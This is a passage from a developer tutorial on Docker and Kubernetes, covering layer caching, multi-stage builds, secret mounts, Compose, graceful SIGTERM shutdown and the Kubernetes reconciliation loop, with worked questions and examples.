# Dockerfile — ordered from least-frequently changed to most-frequently changed
FROM python:3.14-slim

WORKDIR /app

# 1. Things that almost never change: the non-root user
RUN useradd --create-home --uid 10001 appuser

# 2. Copy only dependency metadata so the install layer stays cached
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt

# 3. Copy app source last (changes on every edit)
COPY src/ ./src/

# 4. Drop root privileges (metadata only; a number is easier to verify than a name, see §21)
USER 10001

EXPOSE 8000
CMD ["python", "-m", "uvicorn", "src.main:app", "--host", "0.0.0.0", "--port", "8000"]
```

```bash
# Second build after editing one file in src/ (with a .dockerignore, see below)
docker build -t acme/api:dev .
# [1/6] FROM python:3.14-slim
# [2/6] WORKDIR /app                      CACHED
# [3/6] RUN useradd ...                   CACHED
# [4/6] COPY requirements.txt .           CACHED
# [5/6] RUN pip install ...               CACHED
# [6/6] COPY src/ ./src/                  0.1s
# => exporting to image                   done
```

#### When to Use It & How to Approach Problems with It

1. **Every code edit reinstalls all packages?** Copy the package files and install before you copy the source.
2. **`apt-get install` suddenly returns 404?** A cached package list is old. Put update and install in the same `RUN` line.
3. **A large or slow build context?** Add `.dockerignore` for `.git/`, `node_modules/` and `.env`.
4. **Deleting a file in a later step?** The bytes stay in the earlier layer. Do not add the file at all, or build in stages, as in [topic 6](#6-multi-stage-builds).

- **Strength — blazing-fast incremental builds** Properly ordered layers plus a `.dockerignore` make rebuilds near-instant both locally and in CI.
- **Weakness — hidden bloat from naive `COPY . .`** Forgetting `.dockerignore` sends `.git/`, `node_modules/`, and `.env` into the build context, slowing builds and leaking secrets into image layers.

> **Warning**
>
> **Deleting a file in a later `RUN` instruction does NOT shrink the image.** Layers are immutable: if layer 3 downloads a 200 MB archive and layer 4 runs `rm archive.tar.gz`, layer 3 still ships all 200 MB. Download, unpack, and clean up in the *same* `RUN` command (or use a multi-stage build).

#### `.dockerignore` and cache mounts

Two small additions keep builds fast and clean as the project grows:

1. **`.dockerignore`** lists files that never leave your machine. Without it, `COPY . .` sends `.git/`, local dependencies and `.env` files to the builder. Every file that is sent can also change the cache key.
2. **Cache mounts** (`RUN --mount=type=cache`) keep the package manager's download folder between builds, outside the image. When the lockfile changes, the install layer runs again, but unchanged packages come from the cache instead of the network. The folder never becomes part of a layer, so the image does not grow.

```text
# .dockerignore
.git
node_modules
.venv
__pycache__
.env*
!.env.example
Dockerfile
*.md
```

```dockerfile
# Dockerfile lines with cache mounts (BuildKit, the default builder)
RUN --mount=type=cache,target=/root/.npm npm ci
RUN --mount=type=cache,target=/root/.cache/pip pip install -r requirements.txt
```

### Questions

1. Every code edit makes CI reinstall all npm packages. Fix it

Your teammate writes `COPY . .` at the top of the Dockerfile, followed by `RUN npm ci`. Every time they edit one line of `app.js`, CI spends 3 minutes reinstalling npm packages. Why, and how do you fix it?

#### 1. Copy Package Files First **Reinstall only on dependency change**

Because `COPY . .` hashes every file in the build context. Editing `app.js` changes that layer's cache key, invalidating `RUN npm ci` underneath it. Fix it by copying only `package.json` and `package-lock.json` first, running `RUN npm ci`, and only then running `COPY src/ ./src/`. Now `npm ci` only re-runs when dependencies actually change.

```python
prev_layers = [("FROM", "py3.12"), ("COPY reqs", "h1"), ("RUN pip", "h1"), ("COPY src", "v1")]
curr_layers = [("FROM", "py3.12"), ("COPY reqs", "h1"), ("RUN pip", "h1"), ("COPY src", "v2")]

cache_valid = True
for prev, curr in zip(prev_layers, curr_layers):
    if cache_valid and prev == curr:
        status = "CACHED"
    else:
        cache_valid = False
        status = "REBUILT"
    print(f"{curr[0]:<10} -> {status}")
# FROM       -> CACHED
# COPY reqs  -> CACHED
# RUN pip    -> CACHED
# COPY src   -> REBUILT
```

2. `apt-get install` suddenly fails with 404. Explain the layer cache

A Dockerfile has `RUN apt-get update` on one line and `RUN apt-get install -y curl` on the next. It worked for months. Today you add `git` to the second line and the build fails with `404 Not Found` for a package file. Nothing else changed. Explain it with the layer cache.

#### 1. Update and Install in One Layer **Months-old package index**

1. **Line 1 did not run today.** Its text is the same as months ago and nothing before it changed, so the builder reused the cached layer, with a package index that is months old.
2. **Line 2 did run**, because its text changed. It asked for the exact versions named in the old index, and the mirror deleted those files long ago: 404.
3. **Fix**: put both in one `RUN`, so they are always cached or executed together, and delete the index in the same layer so it does not add size.
4. **The general rule**: the cache key of a `RUN` line is its *text* plus the layers below it, not what the network would return. For the same reason a cached `RUN curl https://…/latest.tar.gz` never gets the new file.

```bash
# Dockerfile
RUN apt-get update \
 && apt-get install -y --no-install-recommends curl git \
 && rm -rf /var/lib/apt/lists/*

# To refresh OS packages on purpose (for example in a weekly rebuild job):
docker build --pull --no-cache -t acme/api:weekly .
```

> **Interactive animation:** `q-5-apt-cache-404`

<a id="6-multi-stage-builds"></a>

## 6. Multi-Stage Builds, Build Secrets & Slim Images

### Theory

- **Pattern** `builder → runtime stage` <!-- great -->
- **Size (Node)** `1.85 GB → 258 MB` <!-- great -->
- **Size (Go)** `1.36 GB → 15 MB` <!-- great -->
- **Secrets** `--mount=type=secret` <!-- great -->

Your application needs compilers (`gcc`, `rustc`, `tsc`), build tools, and dev dependencies to *build*, but none of them to *run*. Shipping build tools in production bloats pull times, wastes memory, and hands an attacker `curl`, `bash`, and a C compiler if your app is ever compromised. A **multi-stage Dockerfile** uses one `FROM ... AS builder` stage to compile and install, then starts a clean runtime `FROM` stage and copies *only* the compiled output across.

> **Diagram:** `two-stage-copy` — Only what `COPY --from` carries across reaches the final image. Stage `builder` (compiler, devDependencies, sources: thrown away) → `COPY --from=builder` moves `dist/`, `node_modules` and `package.json` → stage `runtime` on a fresh `node:26-alpine` base, shipped at 258 MB.

When installing from a private registry during `docker build`, never pass tokens via `ARG` or `ENV`. An `ENV` value is stored in the image configuration, and an `ARG` value shows up in the build history (`docker history`) and in the build provenance that CI attaches to the image. Use BuildKit **secret mounts** (`--mount=type=secret`), which expose the secret only during that single `RUN` step and leave zero trace in the final image.

> **Diagram:** `arg-vs-secret-mount` — `ARG NPM_TOKEN` stays in the image history; a secret mount leaves no trace. Left: `--build-arg NPM_TOKEN=…` → `RUN npm ci` → `docker history` prints the token. Right: `--secret id=npmrc` → `RUN --mount=type=secret npm ci` → no token in the final image or its history.

> **Analogy** 🏗️
>
> **Picture it — scaffolding around a finished building**
>
> You need cranes, concrete mixers, and steel scaffolding to construct an apartment building. Once it is built, you remove all the heavy machinery before tenants move in. Multi-stage builds leave the scaffolding in the builder stage and ship only the finished rooms.

> **Interactive animation:** `multi-stage` — rendered by the page script in the HTML version.

```dockerfile
# Multi-stage Dockerfile for a TypeScript/Node service
FROM node:26-alpine AS builder
WORKDIR /app
COPY package.json package-lock.json ./
# Mount a private npm token safely without baking it into any layer
RUN --mount=type=secret,id=npmrc,target=/root/.npmrc npm ci
COPY tsconfig.json ./
COPY src/ ./src/
RUN npm run build && npm prune --omit=dev

# Final runtime image: no TypeScript compiler, no devDependencies, no .npmrc
FROM node:26-alpine AS runtime
WORKDIR /app
ENV NODE_ENV=production
COPY --from=builder /app/package.json ./
COPY --from=builder /app/node_modules ./node_modules
COPY --from=builder /app/dist ./dist
USER node
EXPOSE 3000
CMD ["node", "dist/server.js"]
```

```bash
# Build with BuildKit secret mount
docker build --secret id=npmrc,src=$HOME/.npmrc -t acme/web:1.0 .
# => [runtime 5/5] COPY --from=builder /app/dist ./dist   0.1s
# => exporting to image                                   done

# The same small Express app: FROM node:26 in one stage, and the file above
docker images --format "{{.Repository}}:{{.Tag}} {{.Size}}" acme/web
# acme/web:single-stage 1.85GB
# acme/web:1.0 258MB
```

#### When to Use It & How to Approach Problems with It

1. **The image holds compilers and dev tools?** Build in one stage and copy only the output into a clean runtime stage.
2. **The build needs a private token?** Use `--mount=type=secret`. Never pass it with `ARG` or `ENV`.
3. **A token already leaked in an image?** Revoke it first, then fix the build. Deleted files stay in layers.
4. **Before you strip the image:** plan how you will debug it without a shell.

- **Strength — smaller, faster, safer images** Fewer OS packages mean faster pod startup, lower registry bills, and dramatically fewer CVEs in security scans.
- **Weakness — debugging stripped images requires new habits** Minimal or distroless images have no `curl` or `bash`, so you debug using logs, metrics, or `kubectl debug` ephemeral containers instead of shelling in.

> **Warning**
>
> **`ARG NPM_TOKEN` is NOT secret.** `docker history --no-trunc <image>` prints it in clear text next to every `RUN` line that came after it: `RUN |1 NPM_TOKEN=… /bin/sh -c npm ci`. Always use `--mount=type=secret`.

#### Choosing the runtime base image

The last `FROM` line decides how much foreign software you ship and must keep patched. From largest to smallest, with sizes measured on disk:

1. **Full image** (`node:26`, 1.8 GB): Debian with compilers and hundreds of packages. Use it only as a build stage.
2. **Slim image** (`node:26-slim`, 360 MB; `python:3.14-slim`, 180 MB): Debian without the build tools. The safe default when a dependency ships prebuilt native code.
3. **Alpine image** (`node:26-alpine`, 253 MB): small, but built on `musl` instead of `glibc`. A binary compiled for glibc fails with the confusing message `no such file or directory`, because the *loader* that the file asks for is missing.
4. **Distroless or hardened image** (`gcr.io/distroless/nodejs26-debian13`, 248 MB; `gcr.io/distroless/static-debian13`, 7 MB): the runtime and nothing else, no shell and no package manager. The gain is not size but fewer packages, so fewer security findings. Docker also offers its Hardened Images free of charge since December 2025.

> **Diagram:** `runtime-base-sizes` — Four runtime bases for Node 26, bars drawn to scale: `node:26` 1.8 GB (build stage only) → `node:26-slim` 360 MB (safe default) → `node:26-alpine` 253 MB (musl) → distroless 248 MB (no shell, fewest packages).

Whichever you choose, pin it: `node:26-alpine` moves to a new build every few weeks. `FROM node:26-alpine@sha256:…` does not, and Renovate or Dependabot can propose the new digest as a reviewed PR.

### Questions

1. Why do Go images shrink far more than Node or Python images?

Why does a Go or Rust service shrink from more than 1 GB to under 20 MB with a multi-stage build, while a Node or Python image stays above 150 MB?

#### 1. Ship Only What Runs **Runtime sets the floor**

Go and Rust compile to one self-contained binary, so the final stage can use `scratch` (empty) or `gcr.io/distroless/static` (a few MB) with no interpreter at all. Python and Node still need their runtime (`python:3.14-slim`, `node:26-alpine`) plus its libraries, and that base alone is 180–250 MB on disk. The multi-stage build still removes the compilers, header files, package manager caches and dev dependencies, which is most of the original size.

A note on numbers: `docker images` shows the unpacked size on disk. A registry shows the *compressed* size, which is what a node downloads, and it is about four times smaller here. Compare only numbers of the same kind.

```javascript
// Disk size in MB, measured with "docker images"
const sizes = { node: { single: 1850, multi: 258 }, go: { single: 1360, multi: 14.6 } };

for (const [lang, { single, multi }] of Object.entries(sizes)) {
  console.log(`${lang}: ${single} -> ${multi} MB (${((1 - multi / single) * 100).toFixed(1)}% smaller)`);
}
// node: 1850 -> 258 MB (86.1% smaller)
// go: 1360 -> 14.6 MB (98.9% smaller)
```

```python
stages = {
    "single_stage_mb": 1850,
    "multi_stage_alpine_mb": 258,
}
savings_pct = (1 - stages["multi_stage_alpine_mb"] / stages["single_stage_mb"]) * 100
print(f"Reduction: {savings_pct:.1f}%")   # Reduction: 86.1%
```

2. A public image leaks an npm token. What is exposed and what now?

A security scan reports that your public image contains an npm token. The Dockerfile has `ARG NPM_TOKEN`, writes it to `.npmrc`, runs `npm ci`, and deletes `.npmrc` in the next line. The author says: "but I delete the file". What is exposed, and what do you do, in which order?

#### 1. Revoke First, Then Fix Build **Deleted files stay in layers**

1. **The file is still there.** The layer that created `.npmrc` was finished before the next `RUN` started. Deleting it later only hides it ([topic 18](#18-container-internals)). Anyone can unpack that layer.
2. **The argument is there too**, in the build history. Even if everything happened in one `RUN`, the token would still be visible.
3. **First revoke the token.** The image is public and may be copied anywhere, so deleting the tag does not help.
4. **Then fix the build** with a secret mount, rebuild, and delete the old tags.
5. **Then prevent it**: use a read-only token that can only install, and scan images in CI (`trivy image --scanners secret`).

```bash
printf 'FROM alpine:3.23\nARG NPM_TOKEN\nRUN echo installing\n' \
  | docker build --build-arg NPM_TOKEN=demo-value -t argtest -
docker history --no-trunc argtest --format '{{.CreatedBy}}' | head -2
# RUN |1 NPM_TOKEN=demo-value /bin/sh -c echo installing # buildkit
# ARG NPM_TOKEN=demo-value
```

> **Interactive animation:** `q-6-leaked-token`

<a id="7-ports-volumes-compose"></a>

## 7. Ports, Volumes & Docker Compose

### Theory

- **Bind address** `0.0.0.0 inside the container` <!-- great -->
- **Publish flag** `-p host:container` <!-- good -->
- **Data persistence** `named volumes` <!-- great -->

Two surprises trip up every developer running their first container:

1. **Networking**: Inside a container, `127.0.0.1` (`localhost`) refers to *the container itself*, not your laptop. Your server must bind to `0.0.0.0` inside the container, and you publish it with `-p 8080:8000` (host port `8080` → container port `8000`).
2. **Storage**: Because a container's writable layer disappears when the container is removed, databases and uploaded files must live in a **named volume** (managed by Docker, survives when the container is deleted and recreated) or a **bind mount** (maps a host directory directly into the container for local hot-reload).

**Docker Compose** puts your entire local stack — app, Postgres, Redis, environment variables, ports, volumes, and an isolated private DNS network where containers reach each other by service name (`postgres:5432`, `redis:6379`) — into one version-controlled `compose.yaml`.

> **Analogy** 🔌
>
> **Picture it — a power strip with labelled sockets**
>
> Instead of running five fragile `docker run` commands from memory every morning, `compose.yaml` is a single wired power strip: flip one switch (`docker compose up`) and your app, database, and cache all power on, plug into the same private network, and mount their persistent drives automatically.

> **Diagram:** `port-path` — A published port reaches the container's eth0, never its loopback. Browser → `localhost:8080` → Docker forwards to `172.17.0.2:8000` → the server on `0.0.0.0:8000` answers; a server on `127.0.0.1:8000` resets the connection.

> **Interactive animation:** `port-mapping` — rendered by the page script in the HTML version.

> **Diagram:** `volume-lifetimes` — After `docker rm`, only data outside the writable layer is still there. Writable layer: 10,000 rows → deleted → starts empty. Named volume: 10,000 rows → kept by Docker → 10,000 rows. Bind mount: `./src` files → kept on the host → same files.

> **Interactive animation:** `volumes` — rendered by the page script in the HTML version.

> **Diagram:** `compose-network` — Compose: one port is published, everything else is reached by service name. Browser → `localhost:8000` → `api` (the only published port) → `db:5432` (data in the `pgdata` volume) and `cache:6379`, both on one private network with its own DNS.

> **Interactive animation:** `compose-up` — rendered by the page script in the HTML version.

```yaml
# compose.yaml — run your app + real Postgres + Redis with one command
services:
  api:
    build: .
    ports:
      - "8000:8000"
    environment:
      DATABASE_URL: postgres://app:devpass@db:5432/appdb
      REDIS_URL: redis://cache:6379/0
    depends_on:
      db:
        condition: service_healthy
      cache:
        condition: service_started

  db:
    image: postgres:18-alpine
    environment:
      POSTGRES_USER: app
      POSTGRES_PASSWORD: devpass
      POSTGRES_DB: appdb
    volumes:
      - pgdata:/var/lib/postgresql     # 18 and newer; up to 17 it was /var/lib/postgresql/data
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U app -d appdb"]
      interval: 3s
      timeout: 3s
      retries: 10

  cache:
    image: redis:8-alpine

volumes:
  pgdata:
```

```bash
# Start the entire stack in the background
docker compose up -d --build
#  Container app-db-1     Healthy
#  Container app-cache-1  Started
#  Container app-api-1    Started

# Tear down containers while keeping Postgres data safe in pgdata volume
docker compose down
#  Container app-api-1    Removed
#  Container app-cache-1  Removed
#  Container app-db-1     Removed
# "down -v" would also delete the pgdata volume, and with it your database
```

#### When to Use It & How to Approach Problems with It

1. **Container is up but `curl` gets an empty reply?** Bind to `0.0.0.0` inside the container and check `-p host:container`.
2. **Data that must survive a new container?** Put it in a named volume, not in the writable layer.
3. **Several services to start by hand?** Describe them in one `compose.yaml` and call each other by service name.
4. **Upgrading a database major version?** Dump first and restore into a new volume. Keep the old one until you have checked the data.

- **Strength — zero-friction onboarding** A new developer clones the repo, runs `docker compose up`, and gets the exact same Postgres and Redis versions used in production within 60 seconds.
- **Weakness — single-host only** Compose does not handle multi-node failover, zero-downtime rolling updates across servers, or autoscaling — that is where Kubernetes enters.

> **Warning**
>
> **`depends_on` without `condition: service_healthy` only waits for the container to start, not for Postgres to accept connections.** Always pair `depends_on` with a `healthcheck` so your app does not crash on boot with `connection refused`.

### Questions

1. The container is up but `curl` gets an empty reply. Find the bug

Your FastAPI container is running (`docker ps` shows `Up 2 minutes` and `0.0.0.0:8000->8000/tcp`), yet `curl http://localhost:8000/health` returns `Empty reply from server` or `Connection reset by peer`. What is the most likely bug?

#### 1. Bind to All Interfaces **Listening on 127.0.0.1 only**

The server inside the container is almost certainly listening on `127.0.0.1:8000` (the default for many dev servers like Flask, Vite, and uvicorn) instead of `0.0.0.0:8000`. Because the container has its own network namespace, Docker's port forwarder delivers the connection to the container's `eth0` address, where nobody listens, so the connection is reset. Bind to `0.0.0.0` and it works. (`127.0.0.1` inside the container is only reachable from inside that container.)

```bash
# Check which interface the process inside the container is bound to
docker exec api ss -tlnp
# State   Recv-Q  Send-Q  Local Address:Port   Peer Address:Port
# LISTEN  0       128     0.0.0.0:8000         0.0.0.0:*
```

2. Upgrade Postgres from 16 to 18 in Compose without losing data

Your Compose file has used `postgres:16-alpine` for a year with the volume `pgdata:/var/lib/postgresql/data`. You change the tag to `18-alpine` and run `docker compose up -d`. The database container exits immediately. Two things changed. Which, and how do you upgrade without losing the data?

#### 1. Dump and Restore into New Volume **New version and new path**

1. **The files are from another major version.** Postgres can never start on the data directory of a different major version. With 17 you would see `FATAL: database files are incompatible with server`.
2. **The image moved its data directory.** Since version 18 the official image stores data in `/var/lib/postgresql/18/docker` and expects the volume at `/var/lib/postgresql`. It refuses to start when it finds the old mount, so that you do not silently get an empty database.
3. **Nothing is lost.** The volume still holds the version 16 files. Set the tag back to `16-alpine` and the old database is there again.
4. **Upgrade path for a small database**: dump with the old version, start the new version with a *new* volume, restore. For a large one use `pg_upgrade`.
5. **The lesson for tags**: a major version tag of a database is part of your data format. Never use `postgres:latest`, because then this happens on a random day.

```bash
# 1. Still on 16: write a dump to the host
docker compose exec -T db pg_dumpall -U app > dump.sql
docker compose down                       # keeps the old volume

# 2. In compose.yaml: image postgres:18-alpine, volume pgdata18:/var/lib/postgresql
docker compose up -d --wait db

# 3. Restore, check, and only then delete the old volume
docker compose exec -T db psql -U app -d postgres < dump.sql   # "app already exists" errors are harmless
docker volume rm app_pgdata
```

> **Interactive animation:** `q-7-postgres-upgrade`

<a id="8-docker-debugging"></a>

## 8. Signals, Graceful Shutdown & Debugging Containers

### Theory

- **Stop sequence** `SIGTERM → wait 10 s → SIGKILL` <!-- great -->
- **Exec form** `CMD ["node", "server.js"]` <!-- great -->
- **Exit 137** `killed by SIGKILL` <!-- bad -->

When Docker or Kubernetes stops a container, it sends `SIGTERM` to **PID 1** inside the container, waits a grace period (10s in Docker, 30s in Kubernetes), and then sends an uncatchable `SIGKILL` (exit code `137`). Two classic developer mistakes break graceful shutdown:

1. **Using shell form (`CMD node server.js`) instead of exec form (`CMD ["node", "server.js"]`)**: Shell form runs your app through `/bin/sh -c`. The shell becomes PID 1 and does *not* forward `SIGTERM` to your app, so the container waits out the whole grace period and is then killed in the middle of requests. (Some shells, such as the one in Alpine, replace themselves when the line is one simple command. Do not rely on it: with a pipe, with another command after yours, or on a Debian base image the shell stays.)
2. **Not handling `SIGTERM` in app code**: Your server must catch `SIGTERM`, stop accepting new connections, finish in-flight requests, close database pools, and exit with code `0`.

There is one more rule that surprises people: **PID 1 is special**. For a normal process, `SIGTERM` without a handler means "terminate". For PID 1 of a container the kernel ignores every signal that has no handler. So exec form alone is not enough; the handler is what makes the difference. The same tiny Node server, stopped with `docker stop`:

```text
CMD ["node","server.js"], no SIGTERM handler      10.2 s   exit 137  (SIGKILL)
CMD ["node","graceful.js"], handler installed      0.2 s   exit 0
docker run --init …, no SIGTERM handler            0.2 s   exit 143  (128 + 15)
```

> **Analogy** 🍽️
>
> **Picture it — closing a restaurant at 10 PM**
>
> `SIGTERM` is flipping the door sign to "Closed" so no new diners walk in, while letting seated guests finish their meal. `SIGKILL` is pulling the main breaker and kicking everyone out mid-bite.

> **Diagram:** `pid1-shell-vs-exec` — Shell form puts `/bin/sh` in front of your app, and SIGTERM stops there. Left: `docker stop` → SIGTERM → PID 1 `/bin/sh -c` → PID 7 `node` hears nothing → SIGKILL after 10 s, exit 137. Right: `docker stop` → SIGTERM → PID 1 `node` → handler runs → exit 0 after 0.2 s.

> **Interactive animation:** `signals-pid1` — rendered by the page script in the HTML version.

> **Diagram:** `stop-timeline` — docker stop: 0.2 seconds with a handler, 10 seconds without. SIGTERM at 0 s; with a handler: drain, exit 0. Without: nothing happens until SIGKILL at 10 s, exit 137.

> **Interactive animation:** `debug-container` — rendered by the page script in the HTML version.

**Code — a server that really drains**

```javascript
import http from "node:http";

const server = http.createServer((req, res) => {
  setTimeout(() => res.end("done"), 200);          // a request that takes 200 ms
});

const shutdown = (signal) => {
  console.log(`${signal}: no new connections, finishing open requests`);
  server.close(() => {                             // called when the last response is sent
    console.log("all requests finished, exit 0");
    process.exit(0);                               // close the database pool before this line
  });
  setTimeout(() => process.exit(1), 8000).unref(); // safety net, shorter than the grace period
};
process.on("SIGTERM", () => shutdown("SIGTERM"));

// Demo: one request is running when the signal arrives
server.listen(0, () => {
  fetch(`http://127.0.0.1:${server.address().port}/`)
    .then((r) => r.text())
    .then((body) => console.log("client received:", body));
  setTimeout(() => process.kill(process.pid, "SIGTERM"), 100);
});
// SIGTERM: no new connections, finishing open requests
// client received: done
// all requests finished, exit 0
```

```python
import signal, sys

# Graceful shutdown handler in a Python service
shutting_down = False

def handle_sigterm(signum, frame):
    global shutting_down
    shutting_down = True
    print("Received SIGTERM: draining in-flight requests...")

signal.signal(signal.SIGTERM, handle_sigterm)
# Simulate receiving SIGTERM
handle_sigterm(signal.SIGTERM, None)
# Received SIGTERM: draining in-flight requests...
print("Shutting down cleanly:", shutting_down)   # Shutting down cleanly: True
```

```bash
# 4-step debugging checklist when a container won't start
# 1. Check status and exit code (0=ok, 1=app error, 127=command not found,
#    137=SIGKILL or out of memory, 139=segfault, 255=could not execute, often wrong CPU type)
docker ps -a --format "table {{.Names}}\t{{.Status}}"
# NAMES   STATUS
# api     Exited (1) 12 seconds ago

# 2. Read stdout/stderr logs
docker logs --tail 50 api
# KeyError: 'DATABASE_URL'

# 3. Inspect full metadata (OOMKilled, env vars, mounts, exit code)
docker inspect api --format '{{.State.ExitCode}} OOM={{.State.OOMKilled}}'
# 1 OOM=false

# 4. Override entrypoint to inspect a crashing image interactively
docker run --rm -it --entrypoint /bin/sh acme/api:dev
# /app $ ls -la
```

#### When to Use It & How to Approach Problems with It

1. **`docker stop` waits the full grace period and exits 137?** The app never handled `SIGTERM`.
2. **Using `CMD node server.js`?** Switch to exec form so the shell does not stand between Docker and your app.
3. **Exec form and still 137?** Add a `SIGTERM` handler. PID 1 ignores signals that have no handler.
4. **In the handler:** stop taking new connections, finish requests, close pools, exit 0. The exit codes are decoded in [topic 17](#17-linux-foundations).

- **Strength — zero-dropped-request deploys** Exec-form `CMD` plus a 10-line `SIGTERM` handler eliminates mysterious 502 errors during rolling updates.
- **Weakness — PID 1 zombie reaping** In Linux, PID 1 is responsible for reaping orphaned child processes. If your app spawns subprocesses, run Docker with `--init` (or `tini`) so zombies do not accumulate.

> **Warning**
>
> **Writing logs to `/var/log/app.log` inside a container makes `docker logs` blind and slowly fills the disk.** Always log to `stdout` and `stderr`. On a plain Docker host you must also switch on rotation, because the default `json-file` driver keeps everything forever: set `"log-opts": { "max-size": "10m", "max-file": "3" }` in `/etc/docker/daemon.json`. In Kubernetes the kubelet rotates container logs for you.

### Questions

1. `docker stop` takes 10 seconds and exits 137. What do you check?

Every time you deploy your Node.js app, `docker stop` takes exactly 10 seconds before exiting with code 137, and users see 502 errors. What are the two things you check first?

#### 1. Exec Form and Signal Handler **SIGTERM never handled**

First, check the `Dockerfile` `CMD`/`ENTRYPOINT`: if it uses shell form or starts through a wrapper (`CMD npm start`), a shell or `npm` is PID 1 and your app may never see the `SIGTERM`. Switch to exec form (`CMD ["node", "server.js"]`). Second, check whether the Node process actually registers a `process.on("SIGTERM", ...)` listener that calls `server.close()` and closes open keep-alive sockets before exiting with `0`.

```javascript
let accepting = true;
const shutdown = (sig) => {
  accepting = false;
  console.log(`Caught ${sig}: closing HTTP server and DB pool`);
};

shutdown("SIGTERM");
// Caught SIGTERM: closing HTTP server and DB pool
console.log("Accepting new traffic:", accepting);   // Accepting new traffic: false
```

2. Exec form is used, but every stop still ends with code 137. Why?

A colleague already uses exec form. `docker exec api ps` shows `node server.js` as PID 1, so the signal clearly reaches Node. Still every stop takes ten seconds and ends with 137. On the laptop, `kill <pid>` ends the same program immediately. Why the difference, and what are the two possible fixes?

#### 1. Handle Signals as PID 1 **Unhandled signal is dropped**

1. **On the laptop** the process is a normal process. It has no handler for `SIGTERM`, so the kernel applies the default action: terminate.
2. **In the container** it is PID 1 of its PID namespace. The kernel protects PID 1: a signal without a handler is simply dropped. After ten seconds Docker sends `SIGKILL`, which cannot be ignored: 137.
3. **Fix A, the right one for a server**: install a handler that drains and exits (see the code in the theory part). You get exit code 0 and no broken requests.
4. **Fix B, for tools you cannot change**: run a tiny init as PID 1 with `docker run --init`, or `tini` in the image. The init forwards the signal and your process is no longer PID 1, so the default action works again. You get a fast stop with exit code 143, but open requests are still cut off.

```bash
docker run -d --name api node:26-alpine node -e 'setInterval(() => {}, 1000)'
time docker stop api                                 # real 0m10.2s
docker inspect api --format '{{.State.ExitCode}}'    # 137

docker run -d --init --name api2 node:26-alpine node -e 'setInterval(() => {}, 1000)'
time docker stop api2                                # real 0m0.2s
docker inspect api2 --format '{{.State.ExitCode}}'   # 143
```

> **Interactive animation:** `q-8-pid1-sigterm`

<a id="unit-3"></a>

## Unit 3 — Kubernetes for Developers

What an application developer actually writes in Kubernetes — Deployments with probes and resources, ConfigMaps and Secrets, Services, and HTTP routes — built on one unifying idea: the reconciliation loop.

<a id="9-k8s-reconcile"></a>

## 9. Kubernetes & the Reconciliation Loop

### Theory

- **Model** `declarative` <!-- great -->
- **You write** `spec (desired state)` <!-- great -->
- **Cluster reports** `status (actual state)` <!-- good -->
- **Debugging** `compare spec vs status` <!-- great -->

Docker runs containers on *one* machine. Kubernetes solves what happens when you have many machines and multiple copies of your service: scheduling pods onto healthy nodes, replacing crashed containers automatically, routing traffic when IPs change, and rolling out new versions without downtime.

Everything in Kubernetes runs on one mechanism: the **reconciliation loop**. You submit YAML declaring your *desired state* (`spec`) to the API server, which stores it in `etcd`. Independent **controllers** constantly watch the API server, compare `spec` (what you asked for) with what really exists, act to close the gap, and write the result into `status` — forever.

> **Analogy** 🌡️
>
> **Picture it — a thermostat, not a light switch**
>
> A light switch is imperative: you flip it on, and if someone turns it off, it stays off. A thermostat is declarative: you set it to 21°C, and it continuously measures the room and nudges the heater. Open a window (a node dies) and the thermostat does not panic — it simply works until the room is 21°C again.

> **Diagram:** `reconcile-loop` — A controller repeats one comparison: spec says 3, status says 2, create 1. `spec.replicas: 3` → controller compares with `status: 2 ready` → 1 missing → creates 1 Pod → status becomes 3 ready → next round finds nothing to do.

> **Interactive animation:** `k8s-reconcile` — rendered by the page script in the HTML version.

> **Diagram:** `ownership-chain` — One apply, four controllers, each owns one step. You write a Deployment → Deployment controller creates a ReplicaSet → ReplicaSet controller creates Pods → Scheduler picks a node → kubelet starts the container; the EndpointSlice controller adds Ready Pods to the Service.

```yaml
# Every Kubernetes object shares this exact four-field skeleton
apiVersion: apps/v1
kind: Deployment
metadata:
  name: checkout-api
  namespace: prod
  labels:
    app: checkout-api
spec:                  # Desired state — what YOU write
  replicas: 3
  selector:
    matchLabels:
      app: checkout-api
  template:
    metadata:
      labels:
        app: checkout-api
    spec:
      containers:
        - name: api
          image: ghcr.io/acme/checkout:1.4.2
          ports:
            - containerPort: 8000
```

```bash
# Apply writes desired state to etcd — it returns BEFORE pods are running
kubectl apply -f deployment.yaml
# deployment.apps/checkout-api configured

# Wait for the controllers to actually converge
kubectl rollout status deployment/checkout-api --timeout=120s
# Waiting for deployment "checkout-api" rollout to finish: 1 of 3 updated replicas...
# deployment "checkout-api" successfully rolled out
```

#### When to Use It & How to Approach Problems with It

1. **`kubectl apply` succeeded?** Only the desired state is saved. Run `kubectl rollout status` to see the Pods converge.
2. **Something looks wrong?** Compare `spec` with `status` and find which controller cannot close the gap.
3. **One odd Pod to inspect?** Change its label so the Service drops it. The ReplicaSet starts a replacement.
4. **Tempted to use `kubectl edit`?** Change the YAML file instead, so the next apply does not undo your fix.

- **Strength — self-healing and portable vocabulary** Rollouts, restarts, health checks, and service discovery work identically on EKS, GKE, AKS, and local `kind`/`k3d`.
- **Weakness — indirect failure modes** Because controllers are asynchronous, `kubectl apply` can succeed while the actual Pod fails 15 seconds later due to a typo in an image tag or missing secret.

> **Warning**
>
> **Never rely on `kubectl edit` in production as a permanent fix.** If your cluster uses GitOps (or the next CI deploy runs), your manual edit will be overwritten silently to match Git. Always commit fixes back to Git.

### Questions

1. `kubectl apply` exits with 0. Is the new code serving traffic?

You run `kubectl apply -f deployment.yaml` and it exits with code 0. Does that mean your new code is serving live traffic?

#### 1. Verify the Rollout Converges **Only the spec is saved**

No. Exit code 0 only means the API server authenticated you, validated the YAML schema, and persisted your `spec` into `etcd`. From there, the Deployment controller creates a ReplicaSet, the ReplicaSet controller creates Pods, the Scheduler assigns them to nodes, and the `kubelet` pulls the image and runs readiness probes. Any of those asynchronous steps can fail. Always verify convergence with `kubectl rollout status`.

```python
desired_replicas = 3
actual_pods = ["api-1", "api-2"]

while len(actual_pods) < desired_replicas:
    new_pod = f"api-{len(actual_pods) + 1}"
    actual_pods.append(new_pod)
    print(f"Reconcile: created {new_pod}")
# Reconcile: created api-3
print("Converged:", actual_pods)   # Converged: ['api-1', 'api-2', 'api-3']
```

2. Pull one odd Pod out of traffic with a single `kubectl` command

One of six Pods of a Deployment behaves strangely: it uses a lot of memory and answers slowly. You want to stop traffic to it at once, keep it running for investigation, and keep full capacity. You are allowed one `kubectl` command. Which one, and why does it work?

#### 1. Relabel to Quarantine the Pod **Full capacity, Pod kept**

